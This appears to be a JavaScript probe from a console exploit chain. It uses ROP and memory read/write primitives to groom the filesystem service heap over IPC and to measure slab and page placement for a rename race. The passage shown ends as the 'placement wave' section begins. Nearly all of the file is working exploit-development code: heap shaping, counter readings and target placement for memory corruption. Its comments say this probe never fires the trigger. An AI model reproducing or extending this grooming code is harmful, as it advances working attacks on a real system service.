// Measure the deterministic placement the so1anum fork builds: shape the heap, release the
// page block in band, then hold two renames of two 0x301 paths in flight and read the
// counters once. The probe sends no live path, commits nothing, and never fires the copy
// trigger.
//
// RUN_TARGET_SATURATION runs the T1 saturation gate alone: the fork's 4+35 class-51 phase and
// fifteen targets across six domain roots, with each target delta logged. It stops before any
// wave and writes nothing.
//
// Usage: npm run send -- --entry llm/bench-probes/probe-placement.mjs <console-ip>
//
// Every buffer address a read uses comes from a validated reply. The loader's
// read64 kills the process on an unmapped address and V8 cannot catch it, so a
// single unchecked `packet + reply.data` is enough to lose the game.

import coreRuntime from "../../src/core/runtime.mjs";
import {nulWrites} from "../../src/core/helpers/wave.mjs";

const {
    allocPage,
    applyCmifContext,
    beginAllocationTracking,
    borrowThreadScheduling,
    buildRawFrame,
    call_rop,
    cloneObject,
    closeDomainObjectNow,
    closeRawThread,
    closeReservationGroup,
    closeHandle,
    cmifReply,
    createRawWorker,
    endAllocationTracking,
    F_SignalToAddress,
    F_Sleep,
    F_WaitForAddress,
    frameArgSlot,
    freeTrackedAllocations,
    GADGET_MEMCPY,
    GADGET_MEMSET,
    getMountHandle,
    IPC_SEND_DISPATCHER,
    ipcCommit,
    ipcCreateDirectory,
    ipcCreateFile,
    ipcDeleteDirectoryRecursively,
    ipcOpenFile,
    ipcStorageRead,
    write8,
    write32,
    normalizedPath,
    openContentStorage,
    openFspSession,
    openReservationGroup,
    prepPacket,
    RAW_THREAD_STACK_SIZE,
    read8,
    read32,
    read64,
    sendIPC,
    startRawWorker,
    waitMs,
    waitRawThread,
    write16,
    write64,
    writeStr,
    writeXDesc,
    log
} = coreRuntime;

const PACKET_BYTES = 0x2000;
const PAGE_OBJECTS = 128;
const OBJECT_BYTES = 0x20;
const EXPECTED_PAGE_BYTES = PAGE_OBJECTS * OBJECT_BYTES;
const PAGE_CYCLES = 3;
const SETTLE_MS = 5;
/* How long the heap is given to hand its pages back, and in what steps: 20 x 50 ms. */
/*
 * Recovery is asynchronous and needs the game to run, so the wait is generous and the curve is
 * logged: one second was not enough after a run that closed fourteen hundred objects, and a
 * refusal costs a reboot. Six seconds of yielding costs nothing in a probe.
 */
const RECOVERY_ATTEMPTS = 60;
const RECOVERY_MS = 100;
/* Attempts between two points of the recovery curve in the log. */
const RECOVERY_LOG_EVERY = 10;
/* Pages that may stay missing at the end of a run and still count as recovered. */
const RECOVERY_SLACK = 0x10000;
/*
 * A full heap reads 0x3A15C0 at entry. Below this the previous run's pages have not come back
 * yet, and a groom measured against 264 pages describes a different heap entirely: the run
 * waits, then stops instead of grooming an unknown state.
 */
const ENTRY_FREE_MIN = 0x300000;
const DEVICE_OPEN_CMD = 400;
const GETENTRY_CMD = 7;
const PATH_BYTES = 0x301;
const PATH_CHARS = 0x300;
const PERMANENT_INDEX = PAGE_OBJECTS - 1;
/*
 * Steps 1 and 6 both open class-51 objects on the root, and the fork prices them at 0x1DA0
 * (cmd 2) and 0x3530 (cmd 200). We measure 0x1B30 for cmd 200 and never tried cmd 2. This
 * sends both on the arena root, one command word apart, and reports the reply before it
 * trusts the cost.
 */
const HEAVY_CMD = 200;
const LIGHT_CMD = 2;
const CARVE_CHUNKS = 5;

/* P2 is settled: the chunks recycle and the page returns with the session. The pipeline
 * below supersedes it as the default phase; set this to true to replay the P2 cycles. */
const RUN_P2 = false;

/* The wave is step 7 of the port: release the page block, then two renames in flight. Set
 * this to false to keep the 5d release measurement alone, without workers. */
const RUN_PLACEMENT_WAVE = true;

/*
 * The fork's grooming order, with our measured primitives. The counts are theirs; the
 * sizes are ours, because every class they rely on was measured on this build: cmd 400 is
 * 0x20, cmd 1200 is 0xD0, a content storage is 0x1B30.
 */
const ORDER = {
    light: 8,
    heavy: 8,
    groups: 8,
    groupObjects: 59,
    parkingPages: 11,
    holePages: 15,
    holeTail: 33,
    /*
     * The control reservation keeps the fork's permanent index, but its size is computed: the
     * burst has to hold the page P, the filling of P, and every page the target span will ask
     * for above it. Whatever the burst holds beyond P is retired before the span opens, so the
     * room the span carves is the room this count reserved, not whatever the heap happened to
     * leave. `synchronizerObjects` is therefore filled in from the plan at run time.
     */
    synchronizerObjects: 0,
    /*
     * Inside the burst's first page, not the fork's index 255. Page 1 of the burst is P; every
     * page the retire gives back is then above it, so the free block the span is carved from
     * starts at P + 0x1000 and nothing is free below it for a best-fit allocator to prefer.
     */
    synchronizerPermanent: 64,
    synchronizerFill: 127,
    targets: 15
};
/*
 * What one content storage costs in the FS heap, and the room the plan keeps above the target
 * span for the wave's own transients. Both are ours; the reference's equivalents are 0x3530 and
 * a shape calibrated on a different heap.
 */
const TARGET_BYTES_ESTIMATE = 0x1B30;
/*
 * The hold population. cmd 2 costs 0x1B48 and a session holds 499 of them (measured, the
 * 500th fails with 0xdbdabe02); 480 leaves margin. The commit's own block cache has to stay
 * free across the wave, because its 64 dirty blocks are 1 MiB of page cache: 256 pages.
 */
const BULK_OBJECT_BYTES = 0x1B48;
const BULK_OBJECT_LIMIT = 480;
/*
 * What the pipeline still needs after the hold, in pages. Measured three times: 8 pages and
 * the reservation burst dies at its 1068th object (0xdf9aba02), 91 pages and it dies at its
 * 2184th (0xdbdaba02) even though 46 pages were still free, because those pages are not
 * available to the class that wants them. 256 is the smallest value that has carried the
 * whole pipeline, and the hold it allows is the reference's own saturation scale.
 */
const GROOM_TAIL_PAGES = 256;
/* Below this the pipeline cannot finish; the hold stops the run instead of starving it. */
const GROOM_FLOOR_BYTES = 0x8000;
/* The fork hands back seven class-2 chunks between reserving the page and opening the span. */
const TARGET_PARKING_RELEASE = 7;
const MEMORY_REPORT_CMD = 1009;
const PERSIST_CMD = 0x57;
const RESERVE_CMD = 1200;
const RUN_CAPACITY = false;
/* One isolated release test, no groom: does closing an object credit the counter at all? */
const RUN_RELEASE_PROBE = false;
/*
 * A page, pinned, filled, then released, and nothing else: no commit, no guards, no trigger,
 * no readback. It answers whether a full page comes back when the game is allowed to run,
 * and it writes nowhere, so it can be repeated without wearing the heap down.
 */
const RUN_RELEASE_STAGE = false;
/*
 * The slab, not the page. A page only comes back when its whole slab is empty, so this opens
 * as many class-2 objects as the table allows, closes every one of them, and measures what
 * returns. A gain of k pages names the slab size: that is the volume a release has to empty
 * before the wave can see a page at all.
 */
const RUN_BURST_STAGE = false;
/*
 * The one lever the remaining chain link needs: a command that holds 0x330-byte objects alive,
 * so the path slab can be emptied of chunks and forced to ask for a page. The read is a counter
 * drop of 0x330 per object, and a transient shows as a drop followed by an equal refund.
 */
const RUN_PERSIST_PROBE = false;
/*
 * The class-42 head, measured directly: eight renames back to back on absent paths, one
 * counter read after each, then one settle. A rename holds two 0x301 scratches while it is in
 * flight, so the sequence says how many chunks the slab offers before it has to carve a page --
 * the number that decides whether the trigger can be its fifth chunk.
 */
const RUN_CLASS42_PROBE = false;
/* Renames in the sequence. */
const CLASS42_PROBE_STEPS = 8;
/*
 * T1, the saturation gate. The fork drains the target class-51 span with four light and
 * thirty-five heavy objects kept alive, then opens fifteen targets on several domain roots.
 * Our single arena stops at ten targets and every target reuses a cached chunk, so the target
 * span is never carved and the 0x340 aim has no run to land in. This mode runs the saturation
 * alone, logs every target delta, and stops before any wave. It writes nothing.
 */
/*
 * Disabled while the two probes share one file: the T1 phase returns before the groom, so with
 * it on no wave is ever reached. Its verdict is already recorded -- 90 targets over 14 roots,
 * none carved -- and it can be re-enabled on its own line.
 */
const RUN_TARGET_SATURATION = false;
const T1_ROOT_COUNT = 14;
const T1_DOMAIN_OBJECT_LIMIT = 18;
const T1_HEAVY_CAPACITY = 10;
const T1_NORMALIZATION_LIGHT = 8;
const T1_PRIMER_HEAVY = 8;
const T1_SATURATION_LIGHT = 4;
const T1_SATURATION_HEAVY = 35;
const T1_TARGETS = 90;
/*
 * The release, in the real pipeline state and without firing: the whole groom runs, then every
 * class-2 object we hold is closed at once and the counter is read twice. No commit, no guards,
 * no trigger, no readback, so nothing is written and the run can be repeated.
 */
const RUN_RELEASE_IN_PIPELINE = false;
/*
 * The complete release inside the armed wave, and nothing after it: no commit, no guards, no
 * trigger. Same question as the isolated test, but in the heap the wave actually runs in, with
 * the commit file open and every session cloned, so the number transfers.
 */
const WAVE_RELEASE_ONLY = false;
/*
 * The release, then the two guard renames and nothing else -- no commit, no trigger, no
 * readback. This is the question that remains after the release was measured: with pages back
 * in the pool, does the path slab take one, or does it keep serving chunks from an old one?
 * A dose near 0x1cc0 means it carved; 0xcc0 means it did not.
 */
const WAVE_DOSE_ONLY = false;
/* Objects the burst asks for: eight pages if the class allows it. */
const BURST_STAGE_OBJECTS = PAGE_OBJECTS * 8;
const CAPACITY_LIMIT = 6000;
const CMIF_MAGIC = 0x49434653;
const SFCO_MAGIC = 0x4F434653;
const PAGE_TRANSIENTS = [0, 0x70, 0xb0];
const COUNTER_COUNT = 16;
const COUNTER_BYTES = COUNTER_COUNT * 8;
const FREE_COUNTER_INDEX = 5;
const DOMAIN_HEADER = 0x10;
const DOMAIN_BOX = 0x20;
const DOMAIN_RESULT = 0x28;
const DOMAIN_OBJECT = 0x30;

/*
 * Fire and forget. `log` belongs to the loader and writes through the game's own console, so
 * awaiting it yields the JS thread to the game loop: milliseconds, in a window measured in
 * hundreds of microseconds. One awaited line between the commit going in flight and the
 * guards being released was enough to push the release past the end of a 14 ms commit and
 * make the guards serialise. Diagnostics therefore never wait.
 */
function note(text) {
    const pending = log(text);

    if (pending && typeof pending.catch === "function") {
        pending.catch(() => {});
    }
}

/*
 * Wait for the pages the run held to come back. Closing does not return them and the counter
 * never sees them leave, but between two runs the whole heap does return, so the release is
 * deferred rather than refused. Chaining probes without a reboot depends on this, so it is
 * measured instead of assumed: read, sleep, read again, and report what came back.
 */
/* The recovery curve as a comma-separated list of hex values, for the log only. */
function curveText(result) {
    return (result && result.curve ? result.curve : []).map(value => hex(value)).join(",");
}

async function reconcileHeap(readerSession, packet, expectedFree) {
    let last = sampleFree(readerSession, packet);

    const curve = [last.ok ? last.free : 0];

    for (let attempt = 0; attempt < RECOVERY_ATTEMPTS; attempt++) {
        if (last.ok && last.free >= expectedFree) {
            return {ok: true, free: last.free, attempts: attempt, expectedFree, curve};
        }

        await waitMs(RECOVERY_MS);
        last = sampleFree(readerSession, packet);

        if ((attempt + 1) % RECOVERY_LOG_EVERY === 0) {
            curve.push(last.ok ? last.free : 0);
        }
    }

    if (last.ok) {
        curve.push(last.free);
    }

    return {
        ok: false, free: last.ok ? last.free : 0,
        attempts: RECOVERY_ATTEMPTS, expectedFree, curve
    };
}

/*
 * Force the path class to carve a fresh page, right before the target span opens. Opening a
 * file runs the same 0x301 normaliser a rename does, so six of them occupy whatever the old
 * slab still had free; the absent-path getentry then asks once more, and that request is the
 * one that carves. Sent in the flat form on a save clone, the shape that answered 0x202 here.
 */
function spawnPathSlab(packet, source) {
    const mount = getMountHandle("save");
    const handle = mount ? cloneObject(mount.handle, mount.objId) : 0;

    if (!handle) {
        return "no-session";
    }

    writeStr(source, WAVE_DIR + "/slab");

    prepPacket(packet, (4 | (1 << 16)) >>> 0, 8, [[16, CMIF_MAGIC], [24, GETENTRY_CMD]]);
    writeXDesc(packet, 8, source, PATH_BYTES);
    applyCmifContext(packet, 9);

    const transport = Number(sendIPC(handle, packet)) >>> 0;
    const result = transport === 0 ? Number(cmifReply(packet).result) >>> 0 : transport;

    closeHandle(handle);

    return "result=" + hex(result);
}

/*
 * What one target allocation did to the counter. A span still cached in its bin charges the
 * object's own chunks, about 0x1B30; a span carved from the page heap charges those chunks and
 * the pages with them. Only the second one is a block that starts where the frontier was, so
 * only the second one can be the block sitting directly above the path slab -- and reading the
 * counter after every target is the only way to know which allocation that was. Without it, a
 * hit on any other target reads as a miss.
 */
function classifyTargetCost(delta, expected) {
    if (delta === null) {
        return "?";
    }

    if (delta >= expected + 0x800) {
        return "front";
    }

    if (delta <= expected + 0x200) {
        return "cached";
    }

    return "between";
}

function hex(value) {
    return "0x" + Number(value).toString(16);
}

function failure(stage, detail) {
    return {ok: false, stage, detail};
}

/*
 * The fork's own accounting gate tolerates two transients, 0x70 and 0xB0, around
 * the expected byte count. They come from the measuring request itself, so an
 * exact match is not required to call a page a page.
 */
function matchesWithTransients(measured, expected) {
    return PAGE_TRANSIENTS.some(item =>
        measured === expected - item || measured === expected + item);
}

/*
 * The counter block of an already answered packet. Split from the send so a worker can do the
 * request and the payload still reads and validates the reply the same way every other sample
 * does: the block only counts once the reply says where it starts and the range fits.
 *
 * `free` is the scalar the placement watches, so every caller gets it, worker-sent or not.
 */
function parseCounterReply(packet) {
    const reply = cmifReply(packet);

    if (reply.result !== 0) {
        return failure("result", "result=" + hex(reply.result));
    }

    const start = Number(reply.data);

    if (!Number.isInteger(start) || start < DOMAIN_HEADER ||
        start + COUNTER_BYTES > PACKET_BYTES) {
        return failure("bounds", "result range " + hex(start) + ".." +
            hex(start + COUNTER_BYTES) + " outside the packet");
    }

    const counters = [];

    for (let index = 0; index < COUNTER_COUNT; index++) {
        counters.push(Number(read64(packet + BigInt(start + index * 8))));
    }

    return {ok: true, counters, start, free: counters[FREE_COUNTER_INDEX]};
}

/*
 * One cmd 1009 request per sample. The command clears its report counters, so issuing it
 * twice would throw away the low-water interval being measured.
 */
function sampleFree(session, packet) {
    prepPacket(packet, 4, 8, [[16, CMIF_MAGIC], [24, MEMORY_REPORT_CMD]]);

    const transport = Number(sendIPC(session, packet)) >>> 0;

    if (transport !== 0) {
        return failure("transport", "transport=" + hex(transport));
    }

    return parseCounterReply(packet);
}

/*
 * ConvertToDomain is a control request, so its reply boxes SFCO at the domain
 * header offset rather than at the later command box. The object id follows the
 * result word, and its offset is read from the reply, then bounds checked.
 */
function openDomainRoot(session, packet) {
    prepPacket(packet, 5, 8, [[16, CMIF_MAGIC], [24, 0], [32, 0]]);

    const transport = Number(sendIPC(session, packet)) >>> 0;

    if (transport !== 0) {
        return failure("transport", "transport=" + hex(transport));
    }

    const magic = Number(read32(packet + BigInt(DOMAIN_HEADER))) >>> 0;

    if (magic !== SFCO_MAGIC) {
        return failure("magic", "reply magic " + hex(magic) + " is not SFCO");
    }

    const reply = cmifReply(packet);

    if (reply.result !== 0) {
        return failure("result", "result=" + hex(reply.result));
    }

    const start = Number(reply.data);

    if (!Number.isInteger(start) || start < DOMAIN_HEADER ||
        start + 4 > PACKET_BYTES) {
        return failure("bounds", "root id at " + hex(start) +
            " outside the packet");
    }

    const root = Number(read32(packet + BigInt(start))) >>> 0;

    return root ? {ok: true, root} : failure("empty", "root id is zero");
}

/*
 * Open one class-2 object per page slot. A domain reply puts its SFCO box at the
 * command box offset, and the object id sits right after it, so every field is
 * read at a constant offset inside the packet we own.
 */
/*
 * One domain command on an already converted root, in the same two-level wire form as
 * `openPageChildren`: outer domain header carrying the root object, inner CMIF carrying the
 * command. A flat packet is not the same message and the server answers 0x2 or 0xc8.
 */
function openDomainCommand(session, root, command, packet) {
    prepPacket(packet, 4, 12, [
        [16, 1], [18, 0x10], [20, root],
        [32, CMIF_MAGIC], [40, command]
    ]);
    write16(packet + 0x12n, 16n);

    const transport = Number(sendIPC(session, packet)) >>> 0;

    if (transport !== 0) {
        return {ok: false, transport, result: 0xFFFFFFFF, object: 0};
    }

    const magic = Number(read32(packet + BigInt(DOMAIN_BOX))) >>> 0;

    if (magic !== SFCO_MAGIC) {
        return {ok: false, transport, result: 0xFFFFFFFF, object: 0, magic};
    }

    const result = Number(read32(packet + BigInt(DOMAIN_RESULT))) >>> 0;
    const objectCount = Number(read32(packet + BigInt(DOMAIN_HEADER))) >>> 0;
    const objectId = Number(read32(packet + BigInt(DOMAIN_OBJECT))) >>> 0;
    const ok = result === 0 && objectCount === 1 && objectId !== 0;

    return {ok, transport, result, object: objectId};
}

function openPageChildren(session, root, packet, count = PAGE_OBJECTS) {
    const objects = [];

    for (let index = 0; index < count; index++) {
        prepPacket(packet, 4, 12, [
            [16, 1], [18, 0x10], [20, root],
            [32, CMIF_MAGIC], [40, DEVICE_OPEN_CMD]
        ]);
        write16(packet + 0x12n, 16n);

        const transport = Number(sendIPC(session, packet)) >>> 0;

        if (transport !== 0) {
            return Object.assign(failure("transport", "object " + index +
                " transport=" + hex(transport)), {objects});
        }

        const magic = Number(read32(packet + BigInt(DOMAIN_BOX))) >>> 0;

        if (magic !== SFCO_MAGIC) {
            return Object.assign(failure("magic", "object " + index +
                " reply magic " + hex(magic) + " is not SFCO"), {objects});
        }

        const result = Number(read32(packet + BigInt(DOMAIN_RESULT))) >>> 0;
        const objectCount = Number(read32(packet + BigInt(DOMAIN_HEADER))) >>> 0;
        const objectId = Number(read32(packet + BigInt(DOMAIN_OBJECT))) >>> 0;

        if (result !== 0 || objectCount !== 1 || !objectId) {
            return Object.assign(failure("open", "object " + index + " result=" + hex(result) +
                " count=" + objectCount + " id=" + hex(objectId)), {objects});
        }

        objects.push(objectId);
    }

    return {ok: true, objects};
}

function closeChildren(session, objects, packet) {
    let failures = 0;

    for (const objectId of objects) {
        if (closeDomainObjectNow(session, objectId, packet) !== 0) {
            failures++;
        }
    }

    return failures;
}

/*
 * One cycle owns its domain session, the way the reserve-and-release arms that
 * already passed on this build do it. Reusing one session across cycles left the
 * domain table state of a cycle visible to the next one, which no earlier run
 * ever measured.
 */
async function runCycle(cycle, readerSession, packet, mode) {
    const label = "cycle " + cycle + " (" + mode + ")";
    const session = openFspSession();

    if (!session) {
        return {ok: false, message: label + ": could not open a session"};
    }

    try {
        note(label + ": session open");

        const converted = openDomainRoot(session, packet);

        if (!converted.ok) {
            return {ok: false, message: label + ": ConvertToDomain " +
                converted.stage + " (" + converted.detail + ")"};
        }

        note(label + ": domain root " + hex(converted.root));

        const before = sampleFree(readerSession, packet);

        if (!before.ok) {
            return {ok: false, message: label + ": baseline cmd 1009 " +
                before.stage + " (" + before.detail + ")"};
        }

        const page = openPageChildren(session, converted.root, packet);

        if (!page.ok) {
            return {ok: false, message: label + ": open failed after " +
                page.detail};
        }

        note(label + ": opened " + page.objects.length + "/" + PAGE_OBJECTS);

        const held = sampleFree(readerSession, packet);

        if (!held.ok) {
            return {ok: false, message: label + ": held cmd 1009 " +
                held.stage + " (" + held.detail + ")"};
        }

        let closed = 0;

        /*
         * `individual` closes every child, the form P2 first asked for. `wrap` converts
         * the current object to a domain once more and closes that single wrapper, which
         * is how openReservationGroup releases a whole group: one close, one atomic free.
         * If the individual form returns nothing and this one returns the page, the wrap
         * is the release primitive and the children are only freed with it.
         */
        if (mode === "wrap") {
            const outer = openDomainRoot(session, packet);

            if (!outer.ok) {
                return {ok: false, message: label + ": wrap " + outer.stage +
                    " (" + outer.detail + ")"};
            }

            closed = closeDomainObjectNow(session, outer.root, packet) === 0 ? 0 : 1;
            note(label + ": wrapped at " + hex(outer.root) +
                " and closed it, failures " + closed);
        } else {
            closed = closeChildren(session, page.objects, packet);
            note(label + ": closed " + page.objects.length +
                " objects, transport failures " + closed);
        }

        await waitMs(SETTLE_MS);

        const returned = sampleFree(readerSession, packet);

        if (!returned.ok) {
            return {ok: false, message: label + ": returned cmd 1009 " +
                returned.stage + " (" + returned.detail + ")"};
        }

        const charge = before.free - held.free;
        const restore = returned.free - before.free;
        let reuse = null;

        /*
         * The reuse reading, which is the one that answers the placement question.
         * The counter reports bytes returned to the page allocator, while the race
         * needs chunks returned to the class free list: a page held by one 0x20
         * residue never moves the counter even though its other 127 chunks are free.
         * Reopening the same count on the same session tells the two apart. A zero
         * charge means the chunks came from the free list and no page was carved.
         */
        if (mode === "reuse") {
            const again = openPageChildren(session, converted.root, packet);

            if (!again.ok) {
                return {ok: false, message: label + ": reopen failed after " +
                    again.detail};
            }

            const second = sampleFree(readerSession, packet);

            if (!second.ok) {
                return {ok: false, message: label + ": reopen cmd 1009 " +
                    second.stage + " (" + second.detail + ")"};
            }

            reuse = returned.free - second.free;
            note(label + ": reopened " + again.objects.length +
                " objects, charge=" + hex(reuse));
            closeChildren(session, again.objects, packet);
            await waitMs(SETTLE_MS);
        }

        const pageCharge = charge === EXPECTED_PAGE_BYTES;
        const emptyReturn = restore === 0;
        const clean = closed === 0 && pageCharge && emptyReturn;
        const tolerated = closed === 0 &&
            matchesWithTransients(charge, EXPECTED_PAGE_BYTES) &&
            matchesWithTransients(restore, 0);

        return {closed, charge, restore, reuse, clean, tolerated, ok: true, free: held.free,
            message: label +
            " before=" + hex(before.free) +
            " held=" + hex(held.free) +
            " returned=" + hex(returned.free) +
            " charge=" + hex(charge) +
            " restore=" + hex(restore) +
            " close-failures=" + closed +
            " page=" + (pageCharge ? "exact" : "off") +
            " return=" + (emptyReturn ? "exact" : "off") +
            " reuse=" + (reuse === null ? "-" : hex(reuse)) +
            " verdict=" + (clean ? "clean" : (tolerated ? "tolerated" : "FAIL"))};
    } finally {
        closeHandle(session);
    }
}

/*
 * One read-only class-42 allocation. GetEntryType copies the 0x301-byte path into a
 * 0x330 class-42 chunk before it looks the entry up, and an absent path answers
 * 0x202, so this asks the class-42 slab for a chunk without touching the save.
 */
function buildGetEntryPacket(packet, source) {
    prepPacket(packet, (4 | (1 << 16)) >>> 0, 8, [[16, CMIF_MAGIC], [24, GETENTRY_CMD]]);
    writeXDesc(packet, 8, source, PATH_BYTES);
}

function sendGetEntry(session, packet) {
    const transport = Number(sendIPC(session, packet)) >>> 0;

    if (transport !== 0) {
        return {ok: false, detail: "transport=" + hex(transport)};
    }

    /*
     * A cloned IFileSystem answers as a plain CMIF object, not a domain one, so the
     * result word sits where cmifReply computes it and 0x28 holds data instead.
     */
    const reply = cmifReply(packet);

    return {ok: true, result: Number(reply.result) >>> 0};
}

/*
 * The construction order of the fork, with our sizes: hold one class-2 page, free
 * its chunks in band, ask the class-42 slab for a chunk afterwards, then release the
 * page. Each step is one counter reading, so the chain is arithmetic rather than a
 * guess, and nothing here writes a path.
 *
 *   f0  entry
 *   f1  page held            (charge = one page)
 *   f2  page freed           (does the free list take the chunks back?)
 *   f3  reopened page        (charge = 0 means the chunks came from the free list)
 *   f4  class-42 lookup      (what a 0x330 chunk costs after the page moved)
 *   f5  page released        (does a page return to the page allocator?)
 */
async function runConstructionOrder(readerSession, packet) {
    const mount = getMountHandle("save");

    if (!mount) {
        note("ORDER: save mount unavailable");
        return;
    }

    const source = allocPage(PATH_BYTES + 0x100);

    writeStr(source, normalizedPath("/NS2_ORDER/absent", PATH_CHARS));

    const entry = sampleFree(readerSession, packet);

    if (!entry.ok) {
        note("ORDER: entry read failed (" + entry.detail + ")");
        return;
    }

    const session = openFspSession();

    if (!session) {
        note("ORDER: could not open the page session");
        return;
    }

    try {
        const root = openDomainRoot(session, packet);

        if (!root.ok) {
            note("ORDER: ConvertToDomain " + root.stage + " (" + root.detail + ")");
            return;
        }

        const page = openPageChildren(session, root.root, packet);

        if (!page.ok) {
            note("ORDER: page open failed after " + page.detail);
            return;
        }

        const held = sampleFree(readerSession, packet);

        if (!held.ok) {
            note("ORDER: held read failed (" + held.detail + ")");
            return;
        }

        /*
         * Keep one object, the fork's permanent, and free the rest. The page stays
         * mapped either way: what this step asks is whether the freed chunks land on
         * the class free list cheaply.
         */
        let freed = 0;

        for (let index = 0; index < PERMANENT_INDEX; index++) {
            if (closeDomainObjectNow(session, page.objects[index], packet) === 0) {
                freed++;
            }
        }

        const freedSample = sampleFree(readerSession, packet);

        if (!freedSample.ok) {
            note("ORDER: freed read failed (" + freedSample.detail + ")");
            return;
        }

        const again = openPageChildren(session, root.root, packet);

        if (!again.ok) {
            note("ORDER: reopen failed after " + again.detail);
            return;
        }

        const reused = sampleFree(readerSession, packet);

        if (!reused.ok) {
            note("ORDER: reuse read failed (" + reused.detail + ")");
            return;
        }

        closeChildren(session, again.objects, packet);

        /*
         * The class-42 actor runs after the page moved, which is the ordering the
         * fork relies on: the chunk it asks for has just been given back. Five calls is
         * one more than a 0x1000 page holds (four 0x330 chunks plus a leftover), so a run
         * that costs nothing to start has taken the page the class-2 release just returned,
         * and a run that charges a page has carved somewhere else.
         */
        const carveBefore = sampleFree(readerSession, packet);
        const guardSession = cloneObject(mount.handle, mount.objId);
        let guardResult = -1;
        let carved = 0;

        if (guardSession) {
            for (let index = 0; index < CARVE_CHUNKS; index++) {
                buildGetEntryPacket(packet, source);

                const sent = sendGetEntry(guardSession, packet);

                if (!sent.ok) {
                    break;
                }

                guardResult = sent.result;
                carved++;
            }

            closeHandle(guardSession);
        }

        const carveAfter = sampleFree(readerSession, packet);

        const lookedUp = sampleFree(readerSession, packet);

        if (!lookedUp.ok) {
            note("ORDER: lookup read failed (" + lookedUp.detail + ")");
            return;
        }

        closeDomainObjectNow(session, page.objects[PERMANENT_INDEX], packet);

        const outer = openDomainRoot(session, packet);

        if (outer.ok) {
            closeDomainObjectNow(session, outer.root, packet);
        }

        closeHandle(session);

        await waitMs(SETTLE_MS);

        const released = sampleFree(readerSession, packet);

        if (!released.ok) {
            note("ORDER: released read failed (" + released.detail + ")");
            return;
        }

        note("CARVE chunks=" + carved + " result=" + hex(guardResult) +
            " cost=" + (carveBefore.ok && carveAfter.ok
            ? hex(carveBefore.free - carveAfter.free) : "?"));

        note("ORDER entry=" + hex(entry.free) +
            " page=" + hex(entry.free - held.free) +
            " freed=" + freed + "/" + PERMANENT_INDEX +
            " after-free=" + hex(freedSample.free - held.free) +
            " reuse=" + hex(freedSample.free - reused.free) +
            " lookup=" + hex(guardResult) +
            " lookup-charge=" + hex(reused.free - lookedUp.free) +
            " page-return=" + hex(released.free - entry.free) +
            " total=" + hex(released.free - entry.free));
    } finally {
        closeHandle(session);
    }
}


/*
 * A burst of class-2 objects on its own domain session, the population the fork builds
 * before it shapes anything. The session is kept because the objects live in its domain
 * table: freeing them means closing it.
 */
/*
 * One arena for the whole pipeline. The fork sends every population command on a single
 * owner session, and a session per burst does not survive the count: the eleventh parking
 * page asked for a nineteenth live session and ConvertToDomain answered 0x1900b. Children
 * release individually on close, which the reuse measurement already proved, so the arena
 * does not have to be rebuilt between steps.
 */
function createArena(packet) {
    const session = openFspSession();

    if (!session) {
        return null;
    }

    const root = openDomainRoot(session, packet);

    if (!root.ok) {
        closeHandle(session);
        return null;
    }

    return {session, root: root.root};
}

/*
 * Several roots, each on its own fsp-srv session. The fork's saturation spreads its objects
 * over more than the ten slots one domain root accepts, so the probe needs the same capacity.
 * A failed root closes the sessions already opened instead of leaking them.
 */
function createArenas(count, packet) {
    const arenas = [];

    for (let index = 0; index < count; index++) {
        const arena = createArena(packet);

        if (!arena) {
            for (const opened of arenas) {
                closeHandle(opened.session);
            }

            return {ok: false, detail: "arena " + index + " did not open"};
        }

        arenas.push(arena);
    }

    return {ok: true, arenas};
}

function createRootUsage(count) {
    return {
        next: 0,
        byRoot: Array.from({length: count}, () => ({heavy: 0, total: 0}))
    };
}

/*
 * The fork caps ten heavy objects per root and the domain table caps the whole population.
 * Pick the next root that accepts the command instead of letting the server answer with a
 * failure partway through the saturation.
 */
function chooseRoot(usage, command) {
    for (let step = 0; step < usage.byRoot.length; step++) {
        const index = (usage.next + step) % usage.byRoot.length;
        const root = usage.byRoot[index];

        if (command === HEAVY_CMD && root.heavy >= T1_HEAVY_CAPACITY) {
            continue;
        }

        if (root.total >= T1_DOMAIN_OBJECT_LIMIT) {
            continue;
        }

        usage.next = (index + 1) % usage.byRoot.length;
        return index;
    }

    return -1;
}

function openOnRoot(arena, usage, rootIndex, opened, command, count, packet, label) {
    for (let index = 0; index < count; index++) {
        const result = openDomainCommand(arena.session, arena.root, command, packet);

        if (!result.ok) {
            return {ok: false, detail: label + " " + index + " result=" + hex(result.result)};
        }

        usage.byRoot[rootIndex].total++;

        if (command === HEAVY_CMD) {
            usage.byRoot[rootIndex].heavy++;
        }

        opened.push({arena, object: result.object, command});
    }

    return {ok: true};
}

function openAcrossRoots(arenas, usage, opened, command, count, packet, label) {
    for (let index = 0; index < count; index++) {
        const rootIndex = chooseRoot(usage, command);

        if (rootIndex < 0) {
            return {ok: false, detail: label + " " + index + " has no root capacity"};
        }

        const arena = arenas[rootIndex];
        const result = openDomainCommand(arena.session, arena.root, command, packet);

        if (!result.ok) {
            return {ok: false, detail: label + " " + index + " result=" + hex(result.result)};
        }

        usage.byRoot[rootIndex].total++;

        if (command === HEAVY_CMD) {
            usage.byRoot[rootIndex].heavy++;
        }

        opened.push({arena, object: result.object, command});
    }

    return {ok: true};
}

function closeOpened(opened, packet) {
    let failures = 0;

    for (let index = opened.length - 1; index >= 0; index--) {
        const item = opened[index];

        if (closeDomainObjectNow(item.arena.session, item.object, packet) !== 0) {
            failures++;
        }
    }

    return failures;
}

function openBurst(arena, packet, count) {
    const page = openPageChildren(arena.session, arena.root, packet, count);

    if (!page.ok) {
        /*
         * A burst that dies half way leaves its objects open. On a table this close to its
         * cap that is a hundred pages of leak, and the next run enters on a heap it never
         * chose, so the partial list travels back with the failure.
         */
        const opened = page.objects ? page.objects.slice() : [];

        if (opened.length > 0) {
            closeChildren(arena.session, opened, packet);
        }

        return {ok: false, detail: "burst open " + page.detail + " released=" + opened.length};
    }

    return {ok: true, session: arena.session, root: arena.root, objects: page.objects};
}

function releaseBurst(burst, packet) {
    if (!burst || !burst.ok) {
        return 0;
    }

    return closeChildren(burst.session, burst.objects, packet);
}

function describeStep(label, before, after, remark) {
    const delta = before.ok && after.ok ? after.free - before.free : null;

    return label +
        " free=" + (after.ok ? hex(after.free) : "read-error") +
        " delta=" + (delta === null ? "?" : hex(delta)) +
        (remark ? " " + remark : "");
}

function signedHex(value) {
    if (!Number.isFinite(value)) {
        return "?";
    }

    if (value < 0) {
        return "-" + hex(-value);
    }

    return hex(value);
}

// ----- Placement wave (step 7) -----

/*
 * The wave the fork fires after its grooming, on the heap steps 1 to 6 just shaped.
 *
